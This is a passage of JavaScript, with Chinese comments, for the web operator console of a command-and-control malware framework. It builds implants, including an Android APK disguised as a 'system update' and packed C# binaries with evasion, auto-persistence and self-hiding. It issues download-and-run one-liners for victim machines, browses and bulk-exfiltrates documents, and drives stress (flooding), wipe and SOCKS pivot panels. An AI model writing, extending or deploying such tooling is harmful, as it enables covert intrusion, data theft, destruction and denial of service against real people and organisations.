    // 回连地址与端口在这里才填进控件，摘要必须之后重算
    renderSummary();
  } catch (e) {
    S.env = null;
  }
}

/* 只重取体积，不碰任何输入框。
 *
 * 构建成功后调用。不能直接复用 loadHosts()：那个函数会把回连地址和
 * 端口输入框重置成服务端默认值，构建完一次就把操作员手填的内容冲掉。
 */
async function reloadSizes() {
  try {
    const j = await api("/api/env");
    S.env = j;
    refreshSizeLabels();
  } catch (e) {
    // 取不到就维持现状，页面上还是上一轮的数字，不影响构建本身
  }
}

async function doBuild() {
  const lang = $("b-lang").value;
  const port = parseInt($("b-port").value || "18443");
  const tr = $("b-tr").value;

  // 构建前拦一道端口错配。端口填错时构建与运行都正常，但载荷连的是没人监听的
  // 端口，握手被 RST，服务端不会有任何连接日志，而界面指标全都正常。
  // 不阻断：可能确实要连另一台服务端。
  if (S.envPorts) {
    const want = S.envPorts[tr];
    if (want && port !== want) {
      const msg = "端口 " + port + " 与本服务端 " + tr + " 传输实际监听的 " +
                  want + " 不一致。这样生成的载荷会连不上，" +
                  "服务端不会留下任何连接日志。确定继续？";
      if (!confirm(msg)) {
        $("b-port").value = want;
        toast("已把端口改回 " + want);
        return;
      }
    }
  }

  const body = {
    name: ($("b-name").value || "yj_01").trim(),
    host: $("b-host").value,
    port: port,
    transport: tr,
    mode: $("b-mode").value,
    sleep: parseInt($("b-sleep").value || "5"),
    jitter: parseInt($("b-jitter").value || "20"),
    lang: lang,
  };
  if (lang === "apk") {
    Object.assign(body, {
      pkg: $("b-pkg").value || "com.android.systemupdate",
      label: $("b-label").value || "系统更新",
    });
  } else if (lang === "linux") {
    // Linux 轨产出单 .py（内嵌 lzma zipapp + 自落盘 stub）。
    // 缺这个分支时，界面的持久化 / 自隐藏三项对 Linux 完全不生效。
    Object.assign(body, {
      dns_domain: $("b-dns").value,
      persist_method: $("b-pm").value,
      autopersist: $("b-autopersist").checked,
      autohide: $("b-autohide").checked,
    });
  } else if (lang === "cs") {
    // C# 同样支持加壳 / 自动隐藏 / 自动持久化：
    //   pack=true 走 .NET 加密壳（cs_packer.py）；
    //   autohide / autopersist 由 Cfg 编译期常量驱动 BootstrapResidency()。
    Object.assign(body, {
      pack: $("b-pack").checked,
      persist_method: $("b-pm").value,
      autopersist: $("b-autopersist").checked,
      autohide: $("b-autohide").checked,
      evasion: $("b-evasion").checked,
      evasion_strict: $("b-evasion-strict").checked,
      // 上线即自动跑完整条对抗链，界面无开关
      auto_ops: true,
      auto_ops_level: "full",
    });
  }
  const hint = {cs: "生成中（csc 编译约 3~8 秒）…",
                linux: "生成中（打包 zipapp 约 1~2 秒）…",
                apk: "生成中（javac + d8 + aapt2 约 10~30 秒）…"};
  const btn = $("build");
  btn.disabled = true;
  btn.textContent = "生成中…";
  $("build-out").textContent = hint[lang] || "生成中…";
  try {
    const j = await api("/api/builds", {method: "POST", body: body});
    const name = (j.path || "").split(/[\\/]/).pop();
    // 加壳状态必须显式回显：加壳失败时不能静默给出明文 exe
    let packLine = "";
    if (j.packed) {
      packLine = '<div class="ok">✓ 已加壳 · ' + fmtSize(j.pack_plain_size) +
                 ' → ' + fmtSize(j.size) + '（' + j.pack_ratio + '%）</div>';
    } else if (j.pack_error) {
      packLine = '<div class="bad">✗ 加壳失败（已回退为明文 exe）: ' +
                 esc(j.pack_error).slice(0, 300) + "</div>";
    }
    let autoLine = "";
    if (body.autohide || body.autopersist) {
      const parts = [];
      if (body.autohide) parts.push("自动隐藏");
      if (body.autopersist) parts.push("自动持久化(" + (body.persist_method || "auto") + ")");
      autoLine = '<div class="dim" style="font-size:11.5px">运行后自动执行: ' +
                 parts.join(" + ") + "，无需下发命令</div>";
    }
    // 一行命令：服务端为本次产物签一次性下载票据（默认 10 分钟 / 最多 3 次），
    // 命令行因此不含 API token：否则 token 会出现在目标机的 ps、
    // shell history、代理日志里。
    let olLine = "";
    if (j.oneliner) {
      olLine =
        '<div style="margin-top:8px;padding:8px;border:1px solid var(--line);' +
        'border-radius:6px;background:var(--bg2)">' +
          '<div class="dim" style="font-size:11.5px;margin-bottom:4px">' +
            "目标机一行命令（下载即运行 · " +
            (j.share_ttl ? Math.round(j.share_ttl / 60) + " 分钟内有效" : "限时有效") +
            " · 最多 " + (j.share_uses || 3) + " 次）</div>" +
          '<code id="b-ol" style="display:block;word-break:break-all;' +
          'font-size:11.5px;line-height:1.5">' + esc(j.oneliner) + "</code>" +
          '<div style="margin-top:6px;display:flex;gap:6px">' +
            '<button class="sm" id="b-olcopy">复制一行命令</button>' +
            (j.oneliner_save
              ? '<button class="sm" id="b-olsave" title="' +
                esc(j.oneliner_save) + '">复制落盘版</button>' : "") +
          "</div>" +
          (j.note ? '<div class="dim" style="font-size:11px;margin-top:5px">' +
                    esc(j.note) + "</div>" : "") +
        "</div>";
    }
    $("build-out").innerHTML =
      '<div class="okline">✓ 已生成</div>' +
      "<div>" + esc(name) + " · " + fmtSize(j.size) + "</div>" +
      packLine + autoLine + olLine +
      '<div style="margin-top:6px;display:flex;gap:6px">' +
        '<button class="sm primary" id="b-dl">下载到本机</button>' +
        '<button class="sm" id="b-again">再生成一个</button>' +
      "</div>";
    if (j.oneliner) {
      const cp = (txt, el) => {
        navigator.clipboard.writeText(txt).then(
          () => { el.textContent = "已复制"; },
          () => { el.textContent = "复制失败，手动选中"; });
      };
      const oc = $("b-olcopy");
      if (oc) oc.onclick = () => cp(j.oneliner, oc);
      const os = $("b-olsave");
      if (os) os.onclick = () => cp(j.oneliner_save, os);
    }
    // 刚构建完，sizes.json 已经更新，把页面上的体积标签刷一遍。
    // 这里单独发一次 env 而不是复用 loadHosts()：后者会顺手把端口
    // 输入框重置成默认值，构建完一次就把操作员手填的端口冲掉。
    reloadSizes();

    // 自动下载并删除服务器副本。先 await 拿到字节，再让服务端删（grace=0）。
    // 删的是磁盘副本，不影响 build 记录：植入体回连校验 server_pub + build_token，
    // 与文件无关，所以服务器不留产物不会让载荷连不上。
    const autoDl = $("b-autodl").checked;
    const dlBtn = $("b-dl");
    if (autoDl) {
      const url = "/api/payloads/" + encodeURIComponent(name);
      dlBtn.textContent = "下载中…";
      dlBtn.disabled = true;
      // 不 await，避免阻塞后面的按钮绑定
      dl(url, {deleteAfter: true}).then(ok => {
        dlBtn.disabled = false;
        if (ok) {
          // 副本已删，再点只会 404，改成终态
          dlBtn.textContent = "已下载 · 服务器副本已删除";
          dlBtn.disabled = true;
          dlBtn.title = "产物已下载到本机，服务器上不再保留";
        } else {
          // 下载失败时服务器副本必须留着。deleteAfter 只在成功分支触发。
          dlBtn.textContent = "重试下载";
          dlBtn.title = "上次下载失败，服务器副本仍在";
          dlBtn.onclick = () => dl(url, {deleteAfter: true})
            .catch(e => toast("下载失败：" + e.message, true));
        }
      });
    } else {
      dlBtn.onclick = () => dl("/api/payloads/" + encodeURIComponent(name))
        .catch(e => toast("下载失败：" + e.message, true));
    }
    $("b-again").onclick = () => {
      // 递增编号，避免连续生成同名文件互相覆盖
      const base = ($("b-name").value || "yj_01").replace(/_\d+$/, "");
      const m = ($("b-name").value || "").match(/_(\d+)$/);
      const n = m ? String(parseInt(m[1]) + 1).padStart(2, "0") : "02";
      $("b-name").value = base + "_" + n;
      updateNameHint();
      $("build-out").innerHTML = "";
      doBuild();
    };
    loadPayloads();
  } catch (e) {
    $("build-out").innerHTML = '<div class="bad">失败: ' + esc(e.message) + "</div>";
  } finally {
    btn.disabled = false;
    btn.textContent = "生成";
  }
}

/* ---------------------------------------------------------- WebSocket -- */
function setWsState(txt, cls) {
  const el = $("ws-state");
  if (!el) return;
  el.textContent = txt;
  el.className = "stat" + (cls ? " " + cls : "");
}

function connectWs() {
  const proto = location.protocol === "https:" ? "wss" : "ws";
  const ws = new WebSocket(proto + "://" + location.host + "/ws?token=" +
                           encodeURIComponent(S.token));
  S.ws = ws;
  ws.onopen = () => setWsState("WS 已连接", "live");
  ws.onclose = () => {
    setWsState("WS 断开", "dead");
    if (S.token) setTimeout(connectWs, 3000);
  };
  ws.onmessage = ev => {
    let m;
    try { m = JSON.parse(ev.data); } catch (e) { return; }
    const k = m.kind, d = m.data || {};
    if (k === "session_new" || k === "session_lost" || k === "session_update") {
      refresh().catch(() => {});
    }
    if (k === "task_output" && d.data) {
      // screenshot 的 output 是 PNG 原始字节，服务端 _jsonable() 转成 base64。
      // 原样落屏会出现 1.7 MB 的 base64 乱码，且 pollTask 还会再贴一次 <img>。
      // 二进制任务跳过文本通道，交给 pollTask 的 data URI 渲染。
      const isBin = typeof d.data === "string" && d.data.length > 4096 &&
                    /^[A-Za-z0-9+/=\r\n]+$/.test(d.data.slice(0, 200));
      if (!isBin) term(esc(typeof d.data === "string" ? d.data : "[二进制]"));
    }
    if (k === "task_done") {
      term('<span class="sys">— 任务 #' + d.task_id + " 结束 —</span>");
      if (S.tab === "tasks") loadTasks();
    }
    pushEvent(k, d);
  };
}

/* 事件流。心跳类（hello / ping / beat）压暗显示，会话与任务事件保持正常亮度。 */
const EVENT_NOISE = new Set(["hello", "ping", "beat", "heartbeat", "pong"]);

function pushEvent(k, d) {
  const el = $("events");
  const t = new Date().toLocaleTimeString();
  const line = document.createElement("div");
  let brief = "";
  if (k === "session_new") brief = (d.username || "?") + "@" + (d.hostname || "?");
  else if (k === "session_lost") brief = d.id + " " + (d.reason || "");
  else if (k === "task_new") brief = "#" + d.task_id + " " + d.cmd;
  else if (k === "task_done") brief = "#" + d.task_id + " status=" + d.status;
  else brief = JSON.stringify(d).slice(0, 80);
  const noise = EVENT_NOISE.has(k) ? " noise" : "";
  line.innerHTML =
    '<span class="k' + noise + '">' + esc(k) + "</span>" +
    '<span class="t">' + esc(t) + "</span>" +
    '<span class="msg">' + esc(brief) + "</span>";
  // 长事件被 CSS 省略号截断，挂 title 让悬停可看全文
  line.title = k + " " + t + " " + brief;
  el.insertBefore(line, el.firstChild);
  while (el.children.length > 60) el.removeChild(el.lastChild);
  // 条数读数只数非噪音事件，否则心跳会把数字冲到 60
  const cnt = $("ev-cnt");
  if (cnt) {
    const real = [...el.children].filter(c => {
      const kk = c.querySelector(".k");
      return kk && !kk.classList.contains("noise");
    }).length;
    cnt.textContent = real ? real + " 条" : "";
  }
}

/* 事件游标推进 + 会话列表兜底刷新。
 *
 * 为什么不能只靠 WebSocket：会话列表原先只在 WS 的 session_new /
 * session_lost / session_update 事件里刷新。WS 一旦断开（Cloudflare 空闲
 * 超时、手机切网、休眠唤醒），这里只是把状态灯点亮成「WS 断开」，
 * 而列表就冻在断开那一刻，新上线的机器看不到、掉线的机器还挂着绿灯。
 * 操作员看到的现象是「载荷明明在跑，面板上什么都没有」。
 *
 * 所以这里顺带每 15 秒拉一次 /api/sessions。事件接口本身仍然是每 4 秒
 * 打一次（它很轻，只推游标），会话接口按 15 秒节流，避免和 WS 正常时
 * 重复刷屏。
 */
let lastSessPull = 0;

async function pollEvents() {
  try {
    const j = await api("/api/events?since=" + S.since);
    (j.events || []).forEach(e => {
      if (e.id > S.since) S.since = e.id;
    });
  } catch (e) {}
  const now = Date.now();
  if (now - lastSessPull > 15000) {
    lastSessPull = now;
    refresh().catch(() => {});
  }
  setTimeout(pollEvents, 4000);
}

function boot() {
  refresh().catch(e => term('<span class="err">' + esc(e.message) + "</span>"));
  connectWs();
  pollEvents();
  loadPayloads();
  // 回连地址候选和真实端口都靠 /api/env 拿，而它需要 token。
  // 页面加载时那次 loadHosts() 跑在登录之前，必然 401，
  // 候选列表就是空的——以前得手动刷新一次页面才正常。
  // 登录成功后 boot() 会再跑一遍，这里必须重新拉。
  loadHosts();
  // 首屏渲染一次配置摘要，进控制台就能看到当前预设的实际参数
  try { renderSummary(); } catch (e) {}
}

/* ------------------------------------------------------------ 绑定 -- */
$("go").onclick = login;
$("tok").onkeydown = e => { if (e.key === "Enter") login(); };
$("logout").onclick = logout;
$("refresh").onclick = () => refresh().catch(() => {});
$("send").onclick = runCmd;
/* 输入行的键盘处理。
   Enter 执行；↑↓ 翻历史（光标不在首/末时优先移动光标，避免打断改长命令）；
   Tab 补全；Esc 清空当前输入；Ctrl+K 开面板。 */
$("cmd").onkeydown = e => {
  if (e.key === "Enter") { e.preventDefault(); runCmd(); return; }
  if (e.key === "Tab") { e.preventDefault(); complete(); return; }
  if (e.key === "Escape") {
    if ($("cmd").value) { $("cmd").value = ""; hideTabHint(); }
    else closePalette();
    return;
  }
  if (e.key === "k" && (e.ctrlKey || e.metaKey)) {
    e.preventDefault();
    if ($("palette").classList.contains("on")) closePalette(); else openPalette();
    return;
  }
  if (e.key === "ArrowUp" || e.key === "ArrowDown") {
    const h = loadHist();
    if (!h.length) return;
    if (S.hi === undefined || S.hi === null) S.hi = h.length;
    // 输入框里已经有半截内容且光标不在两端时，方向键交给浏览器做光标移动
    const inp = $("cmd");
    const atEdge = e.key === "ArrowUp"
      ? inp.selectionStart === 0
      : inp.selectionStart === inp.value.length;
    if (inp.value && !atEdge && S.hi === h.length) return;
    e.preventDefault();
    if (e.key === "ArrowUp") {
      S.hi = Math.max(0, S.hi - 1);
      inp.value = h[S.hi] || "";
    } else {
      S.hi = Math.min(h.length, S.hi + 1);
      inp.value = S.hi >= h.length ? "" : h[S.hi];
    }
    const n = inp.value.length;
    inp.setSelectionRange(n, n);
    hideTabHint();
    return;
  }
  // 开始手打就收起补全提示，免得挡住
  if (e.key.length === 1) hideTabHint();
};

$("pal-q").oninput = () => {
  renderPalette($("pal-q").value);
  const n = $("pal-body").querySelectorAll(".pit").length;
  $("pal-count").textContent = n + " 条";
};
$("pal-q").onkeydown = e => {
  if (e.key === "Escape") { e.preventDefault(); closePalette(); return; }
  if (e.key === "Enter") {
    // 回车直接取第一条，键盘流不用摸鼠标
    const first = $("pal-body").querySelector(".pit");
    if (first) first.click();
    return;
  }
};
$("palette").onclick = e => { if (e.target.id === "palette") closePalette(); };
document.addEventListener("keydown", e => {
  if (e.key === "Escape" && $("palette").classList.contains("on")) closePalette();
});
$("build").onclick = doBuild;

document.querySelectorAll("#tabs button").forEach(b => {
  b.onclick = () => switchTab(b.dataset.tab);
});
document.querySelectorAll("#rtabs button").forEach(b => {
  b.onclick = () => switchRTab(b.dataset.rtab);
});

$("b-lang").onchange = () => {
  syncLangFields();
  updateNameHint();
};
$("b-name").oninput = updateNameHint;
document.querySelectorAll("#presets button").forEach(b => {
  b.onclick = () => applyPreset(b.dataset.preset);
});
// 摘要跟随所有影响产物的字段。漏绑一个就会显示过期配置，比不显示更糟。
["b-host", "b-port", "b-tr", "b-mode", "b-sleep", "b-jitter", "b-pm"]
  .forEach(id => { const e = $(id); if (e) { e.onchange = () => {
    // 传输切到 dns 才需要显示 DNS 域，显隐必须跟着一起走
    if (id === "b-tr") syncLangFields();
    renderSummary();
  }; e.oninput = renderSummary; } });
["b-pack", "b-autopersist", "b-autohide", "b-evasion", "b-evasion-strict"]
  .forEach(id => { const e = $(id); if (e) e.onchange = renderSummary; });
$("fs-mode").onclick = () => {
  setFsMode(S.fsMode === "local" ? "remote" : "local");
};

$("fs-go").onclick = () => loadFiles($("fs-path").value.trim());
$("fs-path").onkeydown = e => {
  if (e.key === "Enter") loadFiles($("fs-path").value.trim());
};
$("fs-up").onclick = () => loadFiles(parentPath(S.fsPath));
$("fs-home").onclick = () => loadFiles(S.fsHome || "");
$("fs-upload").onclick = () => $("fs-file").click();
$("fs-file").onchange = () => {
  if ($("fs-file").files.length) uploadFiles(Array.from($("fs-file").files));
  $("fs-file").value = "";
};
$("fs-mkdir").onclick = async () => {
  if (!S.cur) return;
  const n = prompt("新目录名：");
  if (!n) return;
  try {
    const j = await api("/api/task", {method: "POST",
      body: {session: S.cur, cmd: "mkdir", args: {path: joinPath(S.fsPath, n)}}});
    await waitTask(j.task_id);
    loadFiles(S.fsPath);
  } catch (e) { $("fs-info").textContent = "失败: " + e.message; }
};
$("fs-grab").onclick = async () => {
  if (!S.cur) { $("fs-info").textContent = "先选择会话"; return; }
  const pats = prompt("要打包的文件通配符（分号分隔）：", "*.docx;*.xlsx;*.pdf");
  if (!pats) return;
  $("fs-info").textContent = "打包中（目标机压缩 + 回传，可能需要几分钟）…";
  try {
    const j = await api("/api/grab", {method: "POST",
      body: {session: S.cur, patterns: pats, root: S.fsPath, max_mb: 50}});
    $("fs-info").innerHTML = "已打包 " + (j.count || "?") + " 个文件 → " +
      esc(j.name) + " (" + fmtSize(j.size) + ') <a href="#" id="fs-goto-loot" ' +
      'style="color:var(--acc)">去看看</a>';
    const a = $("fs-goto-loot");
    if (a) a.onclick = (ev) => { ev.preventDefault(); setFsMode("local"); };
  } catch (e) {
    $("fs-info").textContent = "打包失败: " + e.message;
  }
};

$("fs-collect").onclick = async () => {
  if (!S.cur) { $("fs-info").textContent = "先选择会话"; return; }
  const sess = S.sessions.find(x => x.id === S.cur) || {};
  if (sess.meta && sess.meta.lang === "cs") {
    // C# 轨没有 collect 命令，改用 sysinfo 拿同等信息
    $("fs-info").textContent = "C# 轨采集中…";
    try {
      const j = await api("/api/task", {method: "POST",
        body: {session: S.cur, cmd: "sysinfo", args: {}}});
      const t = await waitTask(j.task_id, 60000);
      $("fs-info").textContent = "C# 轨情报见终端输出（" +
        (t.status === 2 ? "成功" : "失败") + "）";
      if (t.output) term(esc(t.output), "sys");
    } catch (e) { $("fs-info").textContent = "失败: " + e.message; }
    return;
  }
  $("fs-info").textContent = "采集中（约 10~40 秒）…";
  try {
    const j = await api("/api/collect", {method: "POST",
      body: {session: S.cur, scope: "all", save: true}});
    const who = (j.report && j.report.hostname) ? j.report.hostname : "目标机";
    $("fs-info").textContent = "已收集 " + who + (j.saved ? " → 回收区 " + j.saved : "");
    if (S.tab === "loot") loadLoot();
  } catch (e) {
    $("fs-info").textContent = "采集失败: " + e.message;
  }
};

// 拖拽上传（整个文件表格作为投放区）
const fsBody = $("fs-body");
fsBody.addEventListener("dragover", e => {
  e.preventDefault();
  fsBody.classList.add("drop-on");
});
fsBody.addEventListener("dragleave", () => fsBody.classList.remove("drop-on"));
fsBody.addEventListener("drop", e => {
  e.preventDefault();
  fsBody.classList.remove("drop-on");
  if (e.dataTransfer.files.length) {
    uploadFiles(Array.from(e.dataTransfer.files));
  }
});

document.querySelectorAll("#dv-src button").forEach(function (b) {
  b.onclick = () => setDeliverSrc(b.dataset.src);
});
$("dv-show-junk").onchange = renderPayloadOptions;
$("dv-exe").onchange = updatePickHint;
$("dv-build").onclick = doDeliver;
$("dv-upload").onclick = doUploadPayload;
$("dv-bait-up").onclick = () => $("dv-bait-file").click();
$("dv-bait-file").onchange = doUploadBait;
$("dv-file").onchange = function () {
  const f = $("dv-file").files[0];
  $("dv-up-hint").textContent = f
    ? "已选 " + f.name + "（" + fmtSize(f.size) + "），点「上传到服务器」。"
    : "上传后会自动出现在②下面，可直接生成。";
};
$("tk-refresh").onclick = loadTasks;
$("tk-all").onchange = loadTasks;
$("pv-set").onclick = () => setPivot($("pv-sess").value);
$("pv-clear").onclick = () => setPivot("");

/* ---- 压测面板 ---- */
document.querySelectorAll("#st-kinds button").forEach(b => {
  b.onclick = () => stKind(b.dataset.kind);
});
["st-threads", "st-sec", "st-pps"].forEach(id => {
  $(id).oninput = stCalc;
});
$("st-all").onchange = () => {
  const on = $("st-all").checked;
  document.querySelectorAll("#st-pickers input[type=checkbox]")
    .forEach(el => { el.checked = on; });
  $("st-pick-info").textContent =
    S.sessions.filter(s => s.alive).length + " 台在线，已选 " + stPicked().size + " 台";
  stCalc();
};
$("st-none").onclick = () => {
  document.querySelectorAll("#st-pickers input[type=checkbox]")
    .forEach(el => { el.checked = false; });
  $("st-all").checked = false;
  stCalc();
};
$("st-go").onclick = doStress;
$("wp-go").onclick = doWipe;
$("st-stop").onclick = () => {
  $("st-body").innerHTML = '<div class="empty">已重置面板（目标机上的任务仍按自己的 sec 参数跑到点）</div>';
  $("st-sum").textContent = "尚未开始";
  $("st-go").disabled = false;
};
$("pv-test").onclick = testPivot;
$("pv-copycurl").onclick = () => {
  const txt = $("pv-usage").textContent;
  navigator.clipboard.writeText(txt).then(
    () => { $("pv-result").textContent = "已复制到剪贴板"; },
    () => { $("pv-result").textContent = "复制失败，手动选中复制"; });
};

// 一键复制：地址 / 账号 / 密码 / 端口拼成可直接粘贴的配置
$("pv-copyall").onclick = () => {
  const p = S._pv || {};
  const txt = [
    "SOCKS5 代理配置",
    "  地址: " + (p.host || "-"),
    "  端口: " + (p.port || "-"),
    "  类型: SOCKS5（勾选「代理 DNS」/ socks5-hostname）",
    "  账号: " + (p.user || "（无）"),
    "  密码: " + (p.pass || "（无）"),
    "",
    "curl 示例: " + $("pv-usage").textContent,
  ].join("\n");
  navigator.clipboard.writeText(txt).then(
    () => { $("pv-tunnel-result").innerHTML =
      '<span class="ok">已复制</span> · 直接粘到浏览器代理插件里'; },
    () => { $("pv-tunnel-result").textContent = "复制失败，手动选中复制"; });
};

// 查服务端 SOCKS 到底起没起、绑在哪，这是「跳板用不了」的第一诊断点
$("pv-socksstatus").onclick = async () => {
  const el = $("pv-tunnel-result");
  el.textContent = "检查中…";
  try {
    const j = await api("/api/pivot");
    const port = j.port || 0;
    const bind = j.bind || "127.0.0.1";
    if (!port) {
      el.innerHTML = '<span class="bad">服务端没开 SOCKS</span> · 重启时加 --socks 1080';
      return;
    }
    const localOnly = (bind === "127.0.0.1" || bind === "localhost" || bind === "::1");
    const hasAuth = !!(j.user && j.pass);
    if (localOnly) {
      el.innerHTML = '服务端 SOCKS <span class="ok">已监听 ' + esc(bind) + ":" + port + "</span>" +
        ' · <b>只绑回环</b>，外网连不上。要直连请把 systemd 的 --socks-bind 改成 0.0.0.0 后重启。';
    } else {
      el.innerHTML = '服务端 SOCKS <span class="ok">已监听 ' + esc(bind) + ":" + port + "</span>" +
        " · 公网可连" +
        (hasAuth ? ' · <span class="ok">认证已启用</span>'
                 : ' · <span class="bad">无认证，任何人可白嫖，尽快配密码</span>');
    }
  } catch (e) {
    el.innerHTML = '<span class="bad">' + esc(e.message) + "</span>";
  }
};

renderKinds();
setDeliverKind("iso");
syncDeliverFields();
applyPreset("quick");
bindCombo("b-host-box", "b-host");
bindCombo("dv-host-box", "dv-host");
// 这里不拉 /api/env：此刻还没登录，必然 401，候选一定是空的。
// 真正的首次拉取在 boot() 里，登录成功后才会执行。
loadPayloads();
renderChips();
renderPalette("");

/* ---- 窄屏抽屉 ---- */
function closeDrawers() {
  $("left-col").classList.remove("open");
  $("right-col").classList.remove("open");
  $("scrim").classList.remove("on");
}
function toggleDrawer(id) {
  const el = $(id);
  const on = !el.classList.contains("open");
  closeDrawers();
  if (on) { el.classList.add("open"); $("scrim").classList.add("on"); }
}
$("l-toggle").onclick = () => toggleDrawer("left-col");
$("r-toggle").onclick = () => toggleDrawer("right-col");
$("scrim").onclick = closeDrawers;
window.addEventListener("keydown", e => { if (e.key === "Escape") closeDrawers(); });

if (S.token) {
  api("/api/ping").then(() => {
    $("login").style.display = "none";
    boot();
  }).catch(() => { logout(); });
}
